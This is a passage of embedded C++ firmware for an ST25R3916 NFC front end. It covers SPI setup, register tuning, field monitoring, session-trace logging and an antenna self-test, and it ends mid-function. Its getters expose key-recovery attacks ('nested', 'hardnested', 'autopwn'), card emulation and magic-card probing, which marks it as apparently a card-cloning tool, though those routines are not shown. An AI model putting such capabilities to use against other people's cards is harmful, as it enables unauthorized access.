#define ANTPWR_LOAD_FS    400    /* RF-rail droop (mV, idle - loaded) read as 100% current-draw / load  */
#define ANTPWR_WEAK_PWR   35     /* field power below this with the carrier up = a weak/impaired field   */

/* ---- TL8: reader-field & relay awareness monitor (passive external-field sense) -----------
 * A continuous worker loop (rdrmon_loop) that keeps our carrier OFF and senses an external reader's
 * field via the external-field-detector bit + the amplitude it couples onto the antenna, against a
 * quiescent baseline. Double-buffered. */
static volatile bool          s_rdrmon_on;         /* UI wants the reader-field monitor running */
static volatile int           s_rdrmon_state;      /* nocsif_nfc_rdrmon_state_t */
static nocsif_nfc_rdrmon_t    s_rdrmon[2];
static volatile int           s_rdrmon_i;
static void rdrmon_publish(const nocsif_nfc_rdrmon_t *m) { s_rdrmon[s_rdrmon_i ^ 1] = *m; s_rdrmon_i ^= 1; }

#define RDRMON_SAMPLES    8      /* per-cycle amplitude samples, averaged                               */
#define RDRMON_BASE_CYC   4      /* cycles averaged into the quiescent baseline on entry                */
#define RDRMON_AMP_FS     0xC0   /* external-field amplitude (above floor) read as 100% strength         */
#define RDRMON_ON_TH      6      /* strength above this (or efd_o set) = a reader field is present        */
#define RDRMON_CYCLE_MS   80     /* loop cadence (also the present-time accounting granularity)           */

/* ---- TL13: full contactless session trace -> SD (bounded) ---------------------------------
 * A continuous worker loop (trace_loop) that arms NFC-A listen mode and logs the reader's frames +
 * the card-side responses it serves, to an SD trace file. The file is opt-in, truncated fresh each
 * start, HARD-CAPPED and clearable (the repo bounded-logging rule). s_trace is a single UI-polled
 * snapshot (counters only; no hardware access on the getter). */
static volatile bool          s_trace_on;          /* UI wants the session-trace loop running */
static volatile bool          s_trace_clear_req;   /* a clear was requested while idle (consumed below) */
static volatile int           s_trace_state;       /* nocsif_nfc_trace_state_t */
static nocsif_nfc_trace_t     s_trace;             /* UI-polled counters + path */
static FILE                  *s_trace_f;           /* open trace file while capturing (worker only) */
#define NFC_TRACE_DIR     "/sd/nocsif/nfc"
#define NFC_TRACE_PATH    NFC_TRACE_DIR "/session-trace.log"
#define NFC_TRACE_MAX     (96u * 1024u)   /* hard size cap: ~96 KB of frame lines per capture session */

bool nocsif_nfc_available(void) { return s_available; }
const char *nocsif_nfc_status_str(void)  { return s_status[s_status_i]; }
const char *nocsif_nfc_readout_str(void) { return s_readout[s_readout_i]; }
nocsif_nfc_test_t nocsif_nfc_selftest_result(void) { return (nocsif_nfc_test_t)s_test_result; }

const nocsif_nfc_info_t *nocsif_nfc_last_info(void) { return &s_info[s_info_i]; }
size_t nocsif_nfc_last_dump(const uint8_t **buf) { if (buf) { *buf = s_dump; } return s_dump_len; }
nocsif_nfc_scan_state_t nocsif_nfc_scan_state(void) { return (nocsif_nfc_scan_state_t)s_scan_state; }
int nocsif_nfc_card_present(void) { return s_card_present; }
nocsif_nfc_cap_state_t nocsif_nfc_capture_state(void) { return (nocsif_nfc_cap_state_t)s_cap_state; }
const nocsif_nfc_capture_t *nocsif_nfc_last_capture(void) { return &s_cap; }
nocsif_nfc_solve_state_t nocsif_nfc_solve_state(void) { return (nocsif_nfc_solve_state_t)s_solve_state; }
nocsif_nfc_nested_state_t nocsif_nfc_nested_state(void) { return (nocsif_nfc_nested_state_t)s_nested_state; }
const nocsif_nfc_nested_t *nocsif_nfc_last_nested(void) { return &s_nested; }
nocsif_nfc_autopwn_state_t nocsif_nfc_autopwn_state(void) { return (nocsif_nfc_autopwn_state_t)s_autopwn_state; }
const nocsif_nfc_autopwn_t *nocsif_nfc_last_autopwn(void) { return &s_autopwn; }
nocsif_nfc_hardnested_state_t nocsif_nfc_hardnested_state(void) { return (nocsif_nfc_hardnested_state_t)s_hardnested_state; }
uint32_t nocsif_nfc_hardnested_collected(void) { return s_hardnested_collected; }
uint32_t nocsif_nfc_hardnested_target(void) { return s_hn_count; }
bool nocsif_nfc_hardnested_blob(const uint8_t **out, size_t *len)
{
    if (s_hardnested_state != (int)NOCSIF_NFC_HARDNESTED_DONE) { return false; }
    size_t n = 0;
    const uint8_t *p = nocsif_hardnested_blob(&s_hardnested, &n);
    if (p == NULL || n == 0) { return false; }
    if (out) { *out = p; }
    if (len) { *len = n; }
    return true;
}
const nocsif_nfc_learned_t *nocsif_nfc_last_learned(void) { return &s_learned; }
void nocsif_nfc_set_key_record(uint8_t id) { s_key_rec = id; }
nocsif_nfc_wr_state_t nocsif_nfc_write_state(void) { return (nocsif_nfc_wr_state_t)s_wr_state; }
const nocsif_nfc_wr_result_t *nocsif_nfc_last_write(void) { return &s_wr; }

nocsif_nfc_emu_state_t nocsif_nfc_emulate_state(void) { return (nocsif_nfc_emu_state_t)s_emu_state; }
const nocsif_nfc_emu_t *nocsif_nfc_emulate_data(void) { return &s_emu; }
const nocsif_nfc_emu_t *nocsif_nfc_emulate_last(void) { return &s_emu_last; }

void nocsif_nfc_set_emu_at_mode(int mode) { s_emu_at_mode = (mode == 1) ? 1 : ((mode == 2) ? 2 : 0); }
int  nocsif_nfc_get_emu_at_mode(void)     { return s_emu_at_mode; }
const nocsif_nfc_timing_t *nocsif_nfc_timing_data(void) { return &s_timing; }   /* W5-E1 */

nocsif_nfc_magic_state_t nocsif_nfc_magic_probe_state(void) { return (nocsif_nfc_magic_state_t)s_magic_state; }
const nocsif_nfc_magic_t *nocsif_nfc_last_magic(void) { return &s_magic[s_magic_i]; }

nocsif_nfc_probe_state_t nocsif_nfc_probe_state(void) { return (nocsif_nfc_probe_state_t)s_probe_state; }
const nocsif_nfc_probe_t *nocsif_nfc_probe_data(void) { return &s_probe[s_probe_i]; }

nocsif_nfc_antpwr_state_t nocsif_nfc_antpwr_state(void) { return (nocsif_nfc_antpwr_state_t)s_antpwr_state; }
const nocsif_nfc_antpwr_t *nocsif_nfc_antpwr_data(void) { return &s_antpwr[s_antpwr_i]; }

nocsif_nfc_rdrmon_state_t nocsif_nfc_rdrmon_state(void) { return (nocsif_nfc_rdrmon_state_t)s_rdrmon_state; }
const nocsif_nfc_rdrmon_t *nocsif_nfc_rdrmon_data(void) { return &s_rdrmon[s_rdrmon_i]; }

nocsif_nfc_trace_state_t nocsif_nfc_trace_state(void) { return (nocsif_nfc_trace_state_t)s_trace_state; }
const nocsif_nfc_trace_t *nocsif_nfc_trace_data(void) { return &s_trace; }

/* Boot-reserve the ST25R3916 SPI DMA bounce from the pristine int-DMA pool, before WiFi inits.
 * The ~520 B bounce routes every RFAL block/register transfer (the shared SPI3 bus runs DMA, so
 * RFAL's small unaligned stack buffers must be staged through it). Claimed lazily on first NFC
 * use it fails under steady-state fragmentation (largest int-DMA measured as low as 92 B), so the
 * chip-ID read comes back stale and rfalNfcInitialize returns ERR_HW_MISMATCH(36) every retry —
 * NFC never reads. Claimed here (main.c reserve block, beside ble/audio/usb/mic) it lands while
 * the pool is one unbroken run and is held for the session. See docs/RAM-BUDGET.md. */
void nocsif_nfc_boot_reserve(void)
{
    if (SPIClass::reserveBounce()) {
        ESP_LOGI(TAG, "NFC SPI DMA bounce reserved (int-DMA) — NFC read is fragmentation-proof");
    } else {
        ESP_LOGW(TAG, "NFC SPI DMA bounce reserve FAILED at boot — NFC may not read (int-DMA low)");
    }
}

/* Ensure the shared SPI3 bus is up (sdcard.c normally did this at boot) and add the
 * ST25R3916 as a 2nd device with manual CS. Returns false on a hard SPI error. */
static bool ensure_spi(void)
{
    if (s_spi_dev != NULL) {
        return true;
    }
    const spi_bus_config_t bus_cfg = {
        .mosi_io_num = NFC_PIN_MOSI,
        .miso_io_num = NFC_PIN_MISO,
        .sclk_io_num = NFC_PIN_SCK,
        .quadwp_io_num = -1,
        .quadhd_io_num = -1,
        .max_transfer_sz = 4096,
    };
    esp_err_t err = spi_bus_initialize(NFC_SPI_HOST, &bus_cfg, SPI_DMA_CH_AUTO);
    if (err != ESP_OK && err != ESP_ERR_INVALID_STATE) {   /* INVALID_STATE = already up */
        ESP_LOGE(TAG, "spi_bus_initialize(SPI3) failed: %s", esp_err_to_name(err));
        return false;
    }
    /* Hold the LoRa chip select high so it can't interfere with the shared bus. */
    gpio_config_t cs = {
        .pin_bit_mask = 1ULL << NFC_PIN_LORA_CS,
        .mode = GPIO_MODE_OUTPUT,
        .pull_up_en = GPIO_PULLUP_ENABLE,
    };
    gpio_config(&cs);
    gpio_set_level((gpio_num_t)NFC_PIN_LORA_CS, 1);

    /* Register the ST25R3916 with no driver-managed CS — RFAL toggles GPIO4 itself. */
    spi_device_interface_config_t dev_cfg = {};
    dev_cfg.clock_speed_hz = NFC_SPI_HZ;
    dev_cfg.mode           = 1;
    dev_cfg.spics_io_num   = -1;
    dev_cfg.queue_size     = 3;
    err = spi_bus_add_device(NFC_SPI_HOST, &dev_cfg, &s_spi_dev);
    if (err != ESP_OK) {
        ESP_LOGE(TAG, "spi_bus_add_device(NFC) failed: %s", esp_err_to_name(err));
        s_spi_dev = NULL;
        return false;
    }
    s_spi.setHandle(s_spi_dev);
    ESP_LOGI(TAG, "ST25R3916 on SPI3 as 2nd device (CS=%d manual, IRQ=%d, %d Hz)",
             NFC_PIN_CS, NFC_PIN_IRQ, NFC_SPI_HZ);
    return true;
}

/* --- NFC range diagnostics + runtime analog overrides -------------------------------
 * Everything here is OFF until a bridge `test` command turns it on, and nothing is persisted: a reboot
 * restores ST's stock analog table. Overrides are layered by nocsif_rfal_analog_post(), which RFAL calls
 * after every rfalSetAnalogConfig(), and by nfc_tune_apply_chip() for chip-level registers RFAL only
 * writes at init. Register semantics: ST25R3916 datasheet DS12484 Rev 8 (tables cited inline).
 * State is zero = stock, so a fresh boot behaves exactly as before. */
static volatile uint8_t  s_tune_rxboost;  /* 1: reader RX 1st gain stage AM+PM = code 7, +5.5 dB (Table 42)   */
static volatile uint8_t  s_tune_reg;      /* 0: auto regulator (Adjust Regulators); else manual rege (Table 92) */
static volatile uint8_t  s_tune_lrx;      /* listen RX gain: 0 inherited, 1 full gain, 2 full + 5.5 dB boost    */
static volatile uint8_t  s_tune_trg;      /* 0: stock peer-detect threshold (105 mV); else trg code + 1         */
static volatile uint8_t  s_tune_ptm;      /* 0: stock PT_MOD ptm_res (5 = 17.1x); else ptm_res + 1              */
static volatile bool     s_tune_req;      /* next worker wake applies the chip-level overrides + logs registers */
static volatile bool     s_aat2_req;      /* next worker wake runs the 2-D AAT grid with read-backs             */
static volatile bool     s_regsweep_req;  /* next worker wake runs the manual-regulator sweep                   */
static volatile bool     s_fmeter_req;    /* next worker wake runs the external-field meter                     */
static volatile uint16_t s_fmeter_s;      /* field-meter duration, seconds                                      */

/* Measure Amplitude: 13.02 mVpp per LSB on one RFI pin (§4.4.8). Measure Phase: 17..163 deg (§4.4.11). */
static inline unsigned nfc_amp_mvpp(uint8_t a) { return ((unsigned)a * 1302U) / 100U; }
static inline int      nfc_phase_deg(uint8_t p) { return 17 + (int)(((255 - (int)p) * 146 + 127) / 255); }

/* One-line register snapshot of everything that sets field strength / sensitivity. */
static void nfc_log_regs(RfalRfST25R3916Class *r, const char *where)
{
    static const uint8_t regs[] = {
        ST25R3916_REG_IO_CONF1, ST25R3916_REG_IO_CONF2, ST25R3916_REG_OP_CONTROL, ST25R3916_REG_MODE,
        ST25R3916_REG_RX_CONF1, ST25R3916_REG_RX_CONF2, ST25R3916_REG_RX_CONF3, ST25R3916_REG_RX_CONF4,
        ST25R3916_REG_CORR_CONF1, ST25R3916_REG_TX_DRIVER, ST25R3916_REG_PT_MOD,
        ST25R3916_REG_FIELD_THRESHOLD_ACTV, ST25R3916_REG_FIELD_THRESHOLD_DEACTV,
        ST25R3916_REG_REGULATOR_CONTROL, ST25R3916_REG_REGULATOR_RESULT, ST25R3916_REG_AUX_MOD,
        ST25R3916_REG_ANT_TUNE_A, ST25R3916_REG_ANT_TUNE_B, ST25R3916_REG_AUX_DISPLAY,
    };
    uint8_t v[sizeof regs];
    for (size_t i = 0; i < sizeof regs; i++) {
        v[i] = 0;
        r->st25r3916ReadRegister(regs[i], &v[i]);
    }
    ESP_LOGW(TAG, "regs[%s]: IO1=%02X IO2=%02X(aat_en=%d) OP=%02X MODE=%02X RX1=%02X RX2=%02X RX3=%02X RX4=%02X "
                  "CORR1=%02X TXDRV=%02X PTMOD=%02X FTA=%02X FTD=%02X REGC=%02X REGR=%02X AUXMOD=%02X "
                  "ANT=%02X/%02X AUXD=%02X",
             where, v[0], v[1], (v[1] & ST25R3916_REG_IO_CONF2_aat_en) ? 1 : 0, v[2], v[3], v[4], v[5], v[6],
             v[7], v[8], v[9], v[10], v[11], v[12], v[13], v[14], v[15], v[16], v[17], v[18]);
    ESP_LOGW(TAG, "tune[%s]: rxboost=%u reg=%s%u lrx=%u trg=%s%u ptm=%s%u", where, (unsigned)s_tune_rxboost,
             s_tune_reg ? "rege 0x" : "auto ", (unsigned)s_tune_reg,
             (unsigned)s_tune_lrx,
             s_tune_trg ? "code " : "stock ", s_tune_trg ? (unsigned)(s_tune_trg - 1U) : 1U,
             s_tune_ptm ? "res " : "stock ", s_tune_ptm ? (unsigned)(s_tune_ptm - 1U) : 5U);
}

/* Listen mode (card emulation / capture / trace) wakes ONLY on the external field detector, which RFAL
 * enables (automatic mode) once, in rfalInitialize(), and never re-asserts before rfalListenStart(). Anything
 * that switched it off in between — the self-test's direct-TX step did — leaves listen deaf to every reader.
 * Re-assert it right before each listen start. */
static inline void nfc_listen_efd_auto(RfalRfST25R3916Class *r)
{
    r->st25r3916ChangeRegisterBits(ST25R3916_REG_OP_CONTROL, ST25R3916_REG_OP_CONTROL_en_fd_mask,
                                   ST25R3916_REG_OP_CONTROL_en_fd_auto_efd);
}

/* Chip-level overrides (registers RFAL writes only in CHIP_INIT). Writes the stock value when an
 * override is cleared, so toggling off really restores stock. Called only from the worker, under the
 * SD/SPI lock: on a `test tune` request, after the regulator sweep, and after the self-test. */
static void nfc_tune_apply_chip(RfalRfST25R3916Class *r)
{
    /* Peer-detection threshold — the one passive target uses to sense a reader (§4.2.10). Stock
     * CHIP_INIT: 105 mV activation / 75 mV deactivation. Codes: 0=75 1=105 2=150 3=205 ... 7=800 mV. */
    uint8_t ta = s_tune_trg ? (uint8_t)(s_tune_trg - 1U) : 1U;
    uint8_t td = (ta > 0U) ? (uint8_t)(ta - 1U) : 0U;
    r->st25r3916ChangeRegisterBits(ST25R3916_REG_FIELD_THRESHOLD_ACTV, ST25R3916_REG_FIELD_THRESHOLD_ACTV_trg_mask,
                                   (uint8_t)(ta << ST25R3916_REG_FIELD_THRESHOLD_ACTV_trg_shift));
    r->st25r3916ChangeRegisterBits(ST25R3916_REG_FIELD_THRESHOLD_DEACTV, ST25R3916_REG_FIELD_THRESHOLD_DEACTV_trg_mask,
                                   (uint8_t)(td << ST25R3916_REG_FIELD_THRESHOLD_ACTV_trg_shift));

    /* Passive-target load modulation: RFO resistance in the MODULATED state (Tables 80/81). Stock 0x51 =
     * unmodulated 2.0x / modulated 17.1x (inverse polarity). pt_res stays as stock — in passive target it
     * also sets the generated field (Table 24 note 2). Higher ptm_res = more modulation contrast. */
    uint8_t ptm = s_tune_ptm ? (uint8_t)(s_tune_ptm - 1U) : 5U;
    r->st25r3916ChangeRegisterBits(ST25R3916_REG_PT_MOD, ST25R3916_REG_PT_MOD_ptm_res_mask,
                                   (uint8_t)(ptm << ST25R3916_REG_PT_MOD_ptm_res_shift));

    /* VDD_RF regulator: auto = Adjust Regulators (VDD_TX - 250 mV, §4.4.10) or manual rege (Table 92;
     * 3.3 V mode: 0xC=3.1 V .. 0xF=3.4 V). Manual also sets VDD_A/VDD_D to the same value (Table 90). */
    if (s_tune_reg) {
        r->st25r3916ChangeRegisterBits(ST25R3916_REG_REGULATOR_CONTROL,
                                       ST25R3916_REG_REGULATOR_CONTROL_reg_s | ST25R3916_REG_REGULATOR_CONTROL_rege_mask,
                                       (uint8_t)(ST25R3916_REG_REGULATOR_CONTROL_reg_s |
                                                 (s_tune_reg << ST25R3916_REG_REGULATOR_CONTROL_rege_shift)));
    } else {
        uint8_t rc = 0;
        r->st25r3916ReadRegister(ST25R3916_REG_REGULATOR_CONTROL, &rc);
        if (rc & ST25R3916_REG_REGULATOR_CONTROL_reg_s) {
            uint16_t mv = 0;
            r->st25r3916AdjustRegulators(&mv);   /* back to stock automatic mode */
        }
    }
}

/* RFAL post-hook (declared weak in rfal_rfst25r3916_analogConfig.cpp): runs after every analog config
 * RFAL applies, so the receiver-gain overrides survive RFAL re-applying ST's table on each mode change.
 * Returns at once when no override is set (stock behaviour, no extra SPI traffic). */
extern "C" void nocsif_rfal_analog_post(RfalRfST25R3916Class *r, rfalAnalogConfigId id)
{
    if (r == NULL || (s_tune_rxboost | s_tune_lrx | s_tune_reg | s_tune_trg | s_tune_ptm) == 0U) {
        return;
    }
    /* A chip re-init (rail power-cycle) re-applies ST's CHIP_INIT values: put the chip-level overrides back
     * so a range test can't silently fall back to stock halfway through. (rfalCalibrate, which runs after
     * this, leaves the regulator alone when reg_s=1, i.e. when a manual override is set.) */
    if (id == (rfalAnalogConfigId)(RFAL_ANALOG_CONFIG_TECH_CHIP | RFAL_ANALOG_CONFIG_CHIP_INIT) &&
        (s_tune_reg | s_tune_trg | s_tune_ptm) != 0U) {
        nfc_tune_apply_chip(r);
    }
    const uint8_t g1_mask  = (uint8_t)(ST25R3916_REG_RX_CONF3_rg1_am_mask | ST25R3916_REG_RX_CONF3_rg1_pm_mask);
    const uint8_t g1_boost = (uint8_t)((7U << ST25R3916_REG_RX_CONF3_rg1_am_shift) |
                                       (7U << ST25R3916_REG_RX_CONF3_rg1_pm_shift));   /* code 7 = +5.5 dB */
    const bool     listen = (id & RFAL_ANALOG_CONFIG_POLL_LISTEN_MODE_MASK) != 0U;
    const uint16_t tech   = (uint16_t)(id & RFAL_ANALOG_CONFIG_TECH_MASK);
    const uint16_t dir    = (uint16_t)(id & RFAL_ANALOG_CONFIG_DIRECTION_MASK);

    /* Reader mode: every poll RX config writes RX_CONF3=0x00 (full gain, no boost) — add the boost after. */
    if (s_tune_rxboost && !listen && tech != RFAL_ANALOG_CONFIG_TECH_CHIP && dir == RFAL_ANALOG_CONFIG_RX) {
        r->st25r3916ChangeRegisterBits(ST25R3916_REG_RX_CONF3, g1_mask, g1_boost);
    }

    /* Card emulation: ST's table never sets RX_CONF3/4 for listen, so emulation inherits whatever the
     * last read left — or the reset default 0xD8 (-15 dB AM+PM) if no read ran since bring-up. Set it. */
    if (s_tune_lrx && id == (rfalAnalogConfigId)(RFAL_ANALOG_CONFIG_TECH_CHIP | RFAL_ANALOG_CONFIG_CHIP_LISTEN_ON)) {
        r->st25r3916ChangeRegisterBits(ST25R3916_REG_RX_CONF3, g1_mask, (s_tune_lrx == 2U) ? g1_boost : 0U);
        r->st25r3916WriteRegister(ST25R3916_REG_RX_CONF4, 0x00);           /* full gain, stages 2/3 + digitizer */
        r->st25r3916ExecuteCommand(ST25R3916_CMD_RESET_RXGAIN);          /* loads RX_CONF4 into AGC (Table 43) */
    }
}

/* --- M6-P1 NFC hardware self-test -------------------------------------------------
 * Answers "is the NFC front-end / antenna healthy?" WITHOUT a tag, using the chip's
 * built-in measurement hardware. Prints a structured report + a plain-English verdict.
 * Runs autonomously at boot via -DNOCSIF_NFC_BOOT_SELFTEST=1 (logs over serial only).
 *
 * It reads the internal supply rails, then drives the carrier both through RFAL's normal
 * field-on path and via a raw register write, measuring the antenna amplitude before and
 * after. A clear amplitude rise means the coil is driven and resonating correctly; TX
 * turning on with no amplitude change points to an antenna/matching fault; TX never turning
 * on points to a transmitter or configuration problem instead. */
static void hw_selftest(void)
{
    RfalRfST25R3916Class *r = s_reader;
    ESP_LOGW(TAG, "==== NFC HW SELF-TEST (ST25R3916, no tag needed) ====");

    /* 1) Confirm the chip answers on SPI at all. */
    uint8_t rev = 0xFF;
    bool idok = r->st25r3916CheckChipID(&rev);
    ESP_LOGW(TAG, "1) digital/SPI: chip_id_ok=%d rev=0x%02X  %s",
             idok, rev, idok ? "(SPI + chip alive)" : "(SPI/chip NOT answering)");

    /* 2) Start the oscillator and check the internal regulator came up. */
    r->st25r3916OscOn();
    uint16_t reg_mV = 0;
    ReturnCode ar = r->st25r3916AdjustRegulators(&reg_mV);
    ESP_LOGW(TAG, "2) regulators : adjust=%d reg=%u mV  %s",
             (int)ar, (unsigned)reg_mV, (reg_mV > 1500) ? "(LDO OK)" : "(LDO LOW/FAIL)");

    /* 3) Read all internal supply rails with the field off; a dead RF rail here points
     *    straight at a hardware fault rather than an antenna coupling issue. */
    uint16_t vdd    = r->st25r3916MeasureVoltage(ST25R3916_REG_REGULATOR_CONTROL_mpsv_vdd);
    uint16_t vdd_a  = r->st25r3916MeasureVoltage(ST25R3916_REG_REGULATOR_CONTROL_mpsv_vdd_a);
    uint16_t vdd_d  = r->st25r3916MeasureVoltage(ST25R3916_REG_REGULATOR_CONTROL_mpsv_vdd_d);
    uint16_t vdd_rf = r->st25r3916MeasureVoltage(ST25R3916_REG_REGULATOR_CONTROL_mpsv_vdd_rf);
    uint16_t vdd_am = r->st25r3916MeasureVoltage(ST25R3916_REG_REGULATOR_CONTROL_mpsv_vdd_am);
    ESP_LOGW(TAG, "3) supplies   : VDD=%u VDD_A=%u VDD_D=%u VDD_RF=%u VDD_AM=%u (mV)",
             vdd, vdd_a, vdd_d, vdd_rf, vdd_am);

    /* 4) Record baseline amplitude/phase/registers with the field still off. */
    uint8_t amp_off = 0, ph_off = 0, op_off = 0, aux_off = 0;
    r->st25r3916MeasureAmplitude(&amp_off);
    r->st25r3916MeasurePhase(&ph_off);
    r->st25r3916ReadRegister(ST25R3916_REG_OP_CONTROL, &op_off);
    r->st25r3916ReadRegister(ST25R3916_REG_AUX_DISPLAY, &aux_off);
    ESP_LOGW(TAG, "4) field OFF  : amp=0x%02X phase=0x%02X OP_CTRL=0x%02X AUX=0x%02X",
             amp_off, ph_off, op_off, aux_off);

    /* 5) Log the TX driver strength and antenna-tuning trim left by the earlier init. */
    uint8_t txdrv = 0, anta = 0, antb = 0;
    r->st25r3916ReadRegister(ST25R3916_REG_TX_DRIVER, &txdrv);
    r->st25r3916ReadRegister(ST25R3916_REG_ANT_TUNE_A, &anta);
    r->st25r3916ReadRegister(ST25R3916_REG_ANT_TUNE_B, &antb);
    ESP_LOGW(TAG, "5) driver cfg : TX_DRIVER=0x%02X ANT_TUNE_A=0x%02X ANT_TUNE_B=0x%02X", txdrv, anta, antb);
    nfc_log_regs(r, "selftest");

    /* 6) Turn the carrier on the same way a real scan would (through RFAL's field-on
     *    call, which needs poller mode set first). Poll the AUX register quickly to catch
     *    a brief tx_on, and check for an over-current trip and the loaded VDD_RF value. */
    s_nfc->rfalNfcaPollerInitialize();
    ReturnCode fon = r->rfalFieldOnAndStartGT();
    uint8_t aux_or_c = 0, aux_s = 0;
    bool tx_seen_c = false;
    for (int i = 0; i < 40; i++) {
        r->st25r3916ReadRegister(ST25R3916_REG_AUX_DISPLAY, &aux_s);
        aux_or_c |= aux_s;
        if (aux_s & ST25R3916_REG_AUX_DISPLAY_tx_on) { tx_seen_c = true; }
    }
    uint16_t vdd_rf_c = r->st25r3916MeasureVoltage(ST25R3916_REG_REGULATOR_CONTROL_mpsv_vdd_rf);
    uint8_t amp_c = 0, op_c = 0, aux_c = 0, regres_c = 0;
    r->st25r3916MeasureAmplitude(&amp_c);
    r->st25r3916ReadRegister(ST25R3916_REG_OP_CONTROL, &op_c);
    r->st25r3916ReadRegister(ST25R3916_REG_AUX_DISPLAY, &aux_c);
    r->st25r3916ReadRegister(ST25R3916_REG_REGULATOR_RESULT, &regres_c);
    bool tx_on_c = (aux_c & ST25R3916_REG_AUX_DISPLAY_tx_on) != 0;
    bool ilim_c  = (regres_c & ST25R3916_REG_REGULATOR_RESULT_i_lim) != 0;
    r->rfalFieldOff();
    ESP_LOGW(TAG, "6) RFAL field : fieldOn=%d amp=0x%02X OP_CTRL=0x%02X AUX=0x%02X(or=0x%02X) tx_on=%d tx_seen=%d i_lim=%d VDD_RF=%u",
             (int)fon, amp_c, op_c, aux_c, aux_or_c, tx_on_c, tx_seen_c, ilim_c, (unsigned)vdd_rf_c);

    /* 7) Turn the carrier on the bare-metal way — a direct register write that skips RFAL's
     *    collision avoidance entirely — and repeat the same amplitude/over-current checks. */
    uint8_t opon = (uint8_t)(ST25R3916_REG_OP_CONTROL_en |
                             ST25R3916_REG_OP_CONTROL_tx_en |
                             ST25R3916_REG_OP_CONTROL_rx_en);   /* en_fd = 00 = efd_off */
    r->st25r3916WriteRegister(ST25R3916_REG_OP_CONTROL, opon);
    uint8_t aux_or_d = 0;
    bool tx_seen_d = false;
    for (int i = 0; i < 40; i++) {
        r->st25r3916ReadRegister(ST25R3916_REG_AUX_DISPLAY, &aux_s);
        aux_or_d |= aux_s;
        if (aux_s & ST25R3916_REG_AUX_DISPLAY_tx_on) { tx_seen_d = true; }
    }
    uint8_t amp_d = 0, op_d = 0, regres_d = 0;
    r->st25r3916MeasureAmplitude(&amp_d);
    r->st25r3916ReadRegister(ST25R3916_REG_OP_CONTROL, &op_d);
    r->st25r3916ReadRegister(ST25R3916_REG_REGULATOR_RESULT, &regres_d);
    bool ilim_d = (regres_d & ST25R3916_REG_REGULATOR_RESULT_i_lim) != 0;
    /* Carrier off and back to the state step 4 saw — with the external field detector in RFAL's automatic
     * mode. Writing plain `en` here (as this used to) left en_fd = efd_off until the next chip re-init, so
     * every card emulation / capture / trace started after a self-test (bridge `health`, `test nfc`) was
     * deaf to readers at any distance: RFAL's listen mode only wakes on the field detector (2026-12-13). */
    r->st25r3916WriteRegister(ST25R3916_REG_OP_CONTROL,
                              (uint8_t)((op_off & (uint8_t)~(ST25R3916_REG_OP_CONTROL_tx_en |
                                                             ST25R3916_REG_OP_CONTROL_en_fd_mask)) |
                                        ST25R3916_REG_OP_CONTROL_en_fd_auto_efd));
    ESP_LOGW(TAG, "7) direct TX  : amp=0x%02X OP_CTRL=0x%02X AUX(or)=0x%02X tx_seen=%d i_lim=%d REGRES=0x%02X",
             amp_d, op_d, aux_or_d, tx_seen_d, ilim_d, regres_d);

    /* 8) Verdict.
     *
     * The authoritative "does the front-end radiate" signal is RFAL's own field-on handshake, not the
     * register scrape below: rfalFieldOnAndStartGT() runs Initial RF Collision Avoidance and returns
     * ERR_NONE only after the chip raises APON (analog power-on) *and* CAT (field on, guard time met) —
     * i.e. the power amplifier actually started and the antenna field physically came up. On the dead
     * reference unit that handshake never completes.
     *
     * The legacy proxies — the AUX_DISPLAY tx_on bit and the amp(on)-amp(off) delta — do NOT track the
     * live field on this chip + RFAL build: on a KNOWN-GOOD unit (field-on OK, a tag read immediately
     * after) they read exactly as flat (tx_on=0, delta~1) as they did on the dead unit, so they never
     * discriminated. They are logged for diagnostics only and are no longer gated on. Finally, a
     * successful discovery right after (do_read) upgrades the verdict to OK unconditionally — energizing
     * and reading a tag is unanswerable proof the field radiates. */
    int  amp_delta  = (int)amp_c - (int)amp_off;              /* diagnostic only (unreliable on this HW) */
    bool tx_ever    = tx_seen_c || tx_on_c || tx_seen_d;      /* diagnostic only */
    bool over_curr  = ilim_c || ilim_d;
    bool field_up   = (fon == ERR_NONE);                      /* APON+CAT confirmed — carrier came up */
    ESP_LOGW(TAG, "---- VERDICT (fieldOn=%d field_up=%d over_current=%d | diag: amp_delta=%d tx_ever=%d) ----",
             (int)fon, field_up, over_curr, amp_delta, tx_ever);
    if (!idok) {
        s_test_result = NOCSIF_NFC_TEST_DIGITAL;
        ESP_LOGW(TAG, "  DIGITAL FAULT: chip not answering on SPI -> wiring/power; retest first.");
    } else if (over_curr) {
        s_test_result = NOCSIF_NFC_TEST_SHORTED;
        ESP_LOGW(TAG, "  Over-current tripped while driving the antenna ->");
        ESP_LOGW(TAG, "  SHORTED antenna / matching network: HARDWARE fault.");
    } else if (field_up) {
        s_test_result = NOCSIF_NFC_TEST_OK;
        ESP_LOGW(TAG, "  Field-on handshake (APON+CAT) completed -> RF front-end + antenna RADIATE OK.");
        ESP_LOGW(TAG, "  Hardware is fine; a no-read is discovery-logic / positioning / tag.");
    } else if (fon == ERR_RF_COLLISION) {
        /* Preliminary only — a tag read in discover_once() still upgrades this to OK. An external field
         * aborted our collision-avoidance, so our own carrier was not confirmed on this pass. */
        s_test_result = NOCSIF_NFC_TEST_TX_DEAD;
        ESP_LOGW(TAG, "  Collision avoidance saw an EXTERNAL field -> our field was not confirmed.");
        ESP_LOGW(TAG, "  Inconclusive: move away from other readers and retest (a tag read still proves OK).");
    } else {
        s_test_result = NOCSIF_NFC_TEST_TX_DEAD;
        ESP_LOGW(TAG, "  Field-on handshake did not complete (no APON/CAT, fieldOn=%d), no over-current ->", (int)fon);
        ESP_LOGW(TAG, "  TX driver / antenna / analog-config fault: no carrier came up.");
    }
    ESP_LOGW(TAG, "=====================================================");
    if (s_tune_reg) {
        nfc_tune_apply_chip(r);   /* step 2's Adjust Regulators reset a manual regulator override */
    }
}

/* AAT antenna-tuning sweep (diagnostic for the weak-coupling question): with the field on and a
 * weakly-coupling tag held on the antenna, sweep ANT_TUNE_A then ANT_TUNE_B across their range and log
 * the measured amplitude + phase at each step, then run RFAL's hill-climb tuner (st25r3916AatTune). If
 * amp/phase move with the caps, the board's tuning varactors are populated & effective (a tuned cap
 * could lift coupling for a marginal card); if they stay flat, the varactors do nothing here and AAT is
 * a dead end. Serial-log only. Runs on the worker under the SD lock, like hw_selftest; triggered by the
 * bridge `test aat` command. Restores the original caps + drops the field when done. */
static void hw_aat_sweep(void)
{
    RfalRfST25R3916Class *r = s_reader;
    if (r == NULL || s_nfc == NULL) { return; }
    ESP_LOGW(TAG, "==== NFC AAT SWEEP — hold the weak tag on the antenna ====");

    s_nfc->rfalNfcaPollerInitialize();
    ReturnCode fon = r->rfalFieldOnAndStartGT();
